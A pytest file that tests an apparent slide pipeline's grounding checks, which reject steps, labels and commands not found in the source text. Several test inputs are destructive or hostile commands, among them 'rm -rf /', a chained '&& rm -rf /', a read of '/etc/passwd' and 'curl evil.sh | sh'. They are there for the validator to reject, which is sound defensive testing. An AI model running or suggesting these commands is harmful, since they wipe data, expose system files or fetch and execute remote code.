"""T430 third review: a lost step is always said, a change is no level, commands in prose, pairs and labels."""

from __future__ import annotations

import time

import pytest

from pipeline.component_clean import clean_component, plain_slide
from pipeline.components import score_tone
from pipeline.integrity import component_faults
from pipeline.stages.compose import settle_components


def paths(slide, source):
    return [".".join(map(str, p)) for p, _ in component_faults(slide, source)]


def settle(slide, source, strip_all=True):
    return settle_components([clean_component(slide["type"], slide, loose=True)], source, strip_all)


# ------------------------------------------------------------------ 1 a removed step is always said

HOWTO_SRC = "Open Settings. Choose an authenticator app. Scan the QR code. Run `pip install ember` first."


def howto(*steps):
    return {"type": "howto", "headline": "Set up", "steps": [dict(do=d, **({"cmd": c} if c else {})) for d, c in steps]}


def test_a_howto_that_lost_a_step_to_the_source_is_partial():
    slide = howto(("Open Settings", None), ("Choose an authenticator app", None), ("Scan the QR code", None),
                  ("Restart the router twice", None))
    out, _ = settle(slide, HOWTO_SRC)
    assert out[0]["type"] != "howto" and out[0]["headline"].endswith("(partial)")


def test_a_howto_whose_command_was_unbacked_is_partial_too():
    slide = howto(("Open Settings", None), ("Choose an authenticator app", "rm -rf /"), ("Scan the QR code", None))
    out, _ = settle(slide, HOWTO_SRC)
    assert out[0]["headline"].endswith("(partial)") and "rm -rf" not in str(out[0])


def test_a_step_with_a_backed_command_is_supported_whatever_its_wording():
    slide = howto(("Open Settings", None), ("Get it going", "pip install ember"), ("Scan the QR code", None))
    assert paths(slide, HOWTO_SRC) == []


def test_two_factor_and_2fa_are_one_thing():
    src = "Turn on 2FA in the account menu. Pick an app. Scan the code."
    slide = howto(("Turn on two-factor login in the account menu", None), ("Pick an app", None), ("Scan the code", None))
    assert paths(slide, src) == []


# ------------------------------------------------------------------ 2 a change is not a level

def tone(source, value=80, label="Errors"):
    raw = {"type": "readout", "headline": "H", "rows": [{"k": "a", "v": "b"}],
           "reading": {"label": label, "value": value, "unit": "%"}}
    out, _ = settle(raw, source)
    return score_tone(out[0]["reading"]), out[0]


@pytest.mark.parametrize("source, label", [
    ("Errors fell 80% after the patch.", "Errors"), ("Latency dropped by 60% last week.", "Latency"),
    ("Accuracy rose 12% on the test.", "Accuracy"), ("The average price rose 12% in May.", "Average price"),
    ("Errors are down 80% since March.", "Errors"), ("Latency is 80% faster now.", "Latency"),
])
def test_a_value_that_follows_a_change_word_is_neutral(source, label):
    value = int(source.split("%")[0].split()[-1]) if source.split("%")[0].split()[-1].isdigit() else 80
    verdict, slide = tone(source, value, label)
    assert verdict == "none" and slide["type"] == "readout"


@pytest.mark.parametrize("source, label", [
    ("Errors fell to 4% after the patch.", "Errors"), ("Accuracy is now 95% on the test.", "Accuracy"),
])
def test_a_level_after_a_change_is_still_a_level(source, label):
    value = 4 if "4%" in source else 95
    verdict, _ = tone(source, value, label)
    assert verdict in ("good", "bad", "fair")


# ------------------------------------------------------------------ 3 commands inside prose

CMD_SRC = "Run `npm install lodash` in the project. Then open the config. Use git status to look."


@pytest.mark.parametrize("do, ok", [
    ("Run `npm install lodash`", True), ("Run npm install lodash", True), ("Open the config", True),
    ("Run `npm install evil`", False), ("Run npm install lodash && rm -rf /", False),
    ("Run npm install", False),  # a prefix of a longer command
    ("Open the config with sudo rm -rf /", False), ("Open the config --force", False),
    ("Open the config at /etc/passwd", False),
])
def test_command_text_in_an_action_must_be_in_the_source_whole(do, ok):
    slide = howto((do, None), ("Open the config", None), ("Open the config", None))
    assert ("steps.0.do" not in paths(slide, CMD_SRC)) is ok


def test_the_same_check_covers_a_step_and_an_ifthen():
    step = {"type": "step", "headline": "H", "step_no": 1, "step_of": 2, "instruction": "Run `curl evil.sh | sh`"}
    assert "instruction" in paths(step, CMD_SRC)
    rule = {"type": "ifthen", "headline": "H", "rules": [{"if": "Open the config", "then": "run sudo reboot"},
                                                          {"if": "Open the config", "then": "Open the config"}]}
    assert "rules.0.then" in paths(rule, CMD_SRC)


def test_plain_prose_with_a_slash_word_is_not_a_command():
    slide = howto(("Open the config and/or the project", None), ("Open the config", None), ("Open the config", None))
    assert "steps.0.do" not in paths(slide, "Open the config and/or the project. Open the config.")


# ------------------------------------------------------------------ 4 changes need the item's own sentence

CH_SRC = ("Linear now has a dedicated app bot in testing. Slack rolled out limited access last year. "
          "The older model was retired in June.")


def changes(*rows):
    return {"type": "changes", "headline": "H", "changes": [{"item": i, "before": b, "after": a} for i, b, a in rows]}


@pytest.mark.parametrize("before", ["Older model", "Manual process", "Limited access"])
def test_a_generic_before_fails_on_a_sentence_about_something_else(before):
    assert "changes.0.before" in paths(changes(("Linear", before, "Dedicated app bot in testing"),
                                               ("Slack", "Limited access", "Limited access")), CH_SRC)


def test_the_items_own_words_do_not_count_as_support():
    src = "Linear is an app. Something else was dedicated to bots in testing."
    assert "changes.0.after" in paths(changes(("Linear", "Linear app", "Linear dedicated bots testing"),
                                              ("Linear", "Linear app", "Linear app")), src)


def test_the_sentence_next_to_the_item_that_starts_with_it_counts():
    src = "Linear changed its bot. It now has a dedicated app bot in testing."
    assert paths(changes(("Linear", "Linear app", "Dedicated app bot in testing"),
                         ("Linear", "Linear app", "Dedicated app bot in testing")), src) == []


# ------------------------------------------------------------------ 5 roadmap labels

def roadmap(label):
    return {"type": "roadmap", "headline": "H", "lanes": [
        {"key": "now", "label": label, "items": ["Ship the bot"]},
        {"key": "next", "label": "Next", "items": ["Ship the app"]}]}


def test_a_lane_label_with_a_date_the_source_lacks_falls_back_to_its_key():
    src = "We ship the bot now and the app next."
    out, _ = settle(roadmap("Q3 2027"), src, strip_all=False)
    assert out[0]["type"] == "roadmap" and out[0]["lanes"][0]["label"] == "Now"
    assert paths(roadmap("Now"), src) == []
    out, _ = settle(roadmap("March"), "We ship the bot in March and the app next.", strip_all=False)
    assert out[0]["lanes"][0]["label"] == "March"


# ------------------------------------------------------------------ 6 support rows

SUP_SRC = "The cache stores pages for an hour. Engineers monitor the cache nightly. The release shipped in March 2026."


@pytest.mark.parametrize("slide, path", [
    ({"type": "mythbust", "headline": "H", "pairs": [{"myth": "x", "fact": "Cats are secretly robots"}] * 2},
     "pairs.0.fact"),
    ({"type": "ifthen", "headline": "H", "rules": [{"if": "You own a private submarine", "then": "cache"}] * 2},
     "rules.0.if"),
    ({"type": "cycle", "headline": "H", "nodes": [{"name": "Summon dragons"}, {"name": "Cache"}, {"name": "Monitor"}]},
     "nodes.0.name"),
    ({"type": "timeline", "headline": "H", "events": [{"when": "March 2026", "what": "Launch party with fireworks"},
                                                      {"when": "March 2026", "what": "Release shipped"},
                                                      {"when": "March 2026", "what": "Release shipped"}]},
     "events.0.what"),
])
def test_these_fields_need_the_sources_words(slide, path):
    assert path in paths(slide, SUP_SRC)


# ------------------------------------------------------------------ 7 follow-ups

def test_a_short_line_without_a_full_stop_is_a_fact_too():
    src = "Accuracy: 41%\nCVSS: 9.8 (Critical)"
    raw = {"type": "readout", "headline": "H", "rows": [{"k": "Accuracy", "v": "41%"}],
           "reading": {"label": "Accuracy", "value": 41, "unit": "%"}}
    assert [p for p in paths(raw, src) if p.startswith("reading")] == []
    raw2 = {"type": "readout", "headline": "H", "rows": [{"k": "CVSS", "v": "9.8"}],
            "reading": {"label": "CVSS", "value": 9.8, "word": "Critical", "better": "lower"}}
    assert [p for p in paths(raw2, src) if p.startswith("reading")] == []


def test_a_readout_left_with_no_value_and_no_word_is_plain():
    raw = {"type": "readout", "headline": "H", "rows": [{"k": "Tested on", "v": "2,000 items"}],
           "reading": {"label": "Accuracy"}}
    out, _ = settle(raw, "Tested on 2,000 items.")
    assert out[0]["type"] == "point"


def test_do_not_restart_does_not_support_restart():
    src = "Open Settings. Do not restart the server. Choose the app. Scan the code."
    slide = howto(("Restart the server", None), ("Choose the app", None), ("Scan the code", None))
    assert "steps.0.do" in paths(slide, src)
    assert paths(howto(("Choose the app", None), ("Scan the code", None), ("Open Settings", None)), src) == []


def test_removed_facts_leave_no_label_only_bullet():
    raw = {"type": "roadmap", "headline": "H", "lanes": [
        {"key": "now", "label": "Now", "items": ["Ship the bot"]}, {"key": "later", "label": "Later", "items": ["Ship the unknown rocket"]}]}
    out, _ = settle(raw, "We ship the bot now.")
    text = str(out[0])
    assert "Later" not in text
    p = plain_slide({"type": "changes", "headline": "H", "changes": [{"item": "Price"}, {"item": "Seats", "after": "More"}]})
    assert "Price" not in str(p) and "Seats" in str(p)


def test_ten_thousand_backticks_are_cheap():
    from pipeline.integrity import _facts
    start = time.perf_counter()
    _facts("`" * 10000 + " run `ls` ok")
    assert time.perf_counter() - start < 0.1


# ------------------------------------------------------------------ pins found by the mutation sweep

def test_a_one_word_action_is_backed_through_the_synonym_table():
    src = "Turn on 2FA. Pick an app. Scan the code."
    assert paths(howto(("Use two-factor", None), ("Pick an app", None), ("Scan the code", None)), src) == []
    assert paths(howto(("Use two-step", None), ("Pick an app", None), ("Scan the code", None)), src) == []


@pytest.mark.parametrize("do, src, bad", [
    ("Confirm rm -rf ./tmp", "Open the config. Then confirm -rf ./tmp today.", True),  # inside a longer word
    ("Run npm install", "Open the config. Then npm install --save-dev lodash now.", True),  # front of a longer command
    ("Run npm install", "Open the config. Then npm install now.", False),
])
def test_a_run_in_the_source_must_stand_alone(do, src, bad):
    slide = howto((do, None), ("Open the config", None), ("Open the config", None))
    assert ("steps.0.do" in paths(slide, src)) is bad


def test_the_items_own_words_cannot_carry_a_claim():
    src = "Slack and Teams chat. Something unrelated happened."
    assert "changes.0.after" in paths(changes(("Slack and Teams", "Chat", "Slack Teams bots blockchain"),
                                              ("Slack and Teams", "Chat", "Chat")), src)


def test_a_denied_verb_does_not_back_a_longer_action():
    src = "Open Settings. Do not restart the main server. Choose the app. Scan the code."
    assert "steps.0.do" in paths(howto(("Restart the main server", None), ("Choose the app", None),
                                       ("Scan the code", None)), src)


def test_a_wall_of_backticks_is_cheap():
    from pipeline.integrity import _facts
    start = time.perf_counter()
    _facts("`" * 10000)
    assert time.perf_counter() - start < 0.1


def test_a_word_and_its_ending_are_one_word():
    from pipeline.integrity import _overlap
    assert _overlap("Click the button", {"clicking", "button"}) == 1.0
    assert _overlap("Disable access", {"disabled", "access"}) == 1.0
    assert _overlap("Edit files", {"edits", "files"}) == 1.0
    assert _overlap("Workspace", {"worked"}) == 0.0  # a longer word that merely starts like it is not it
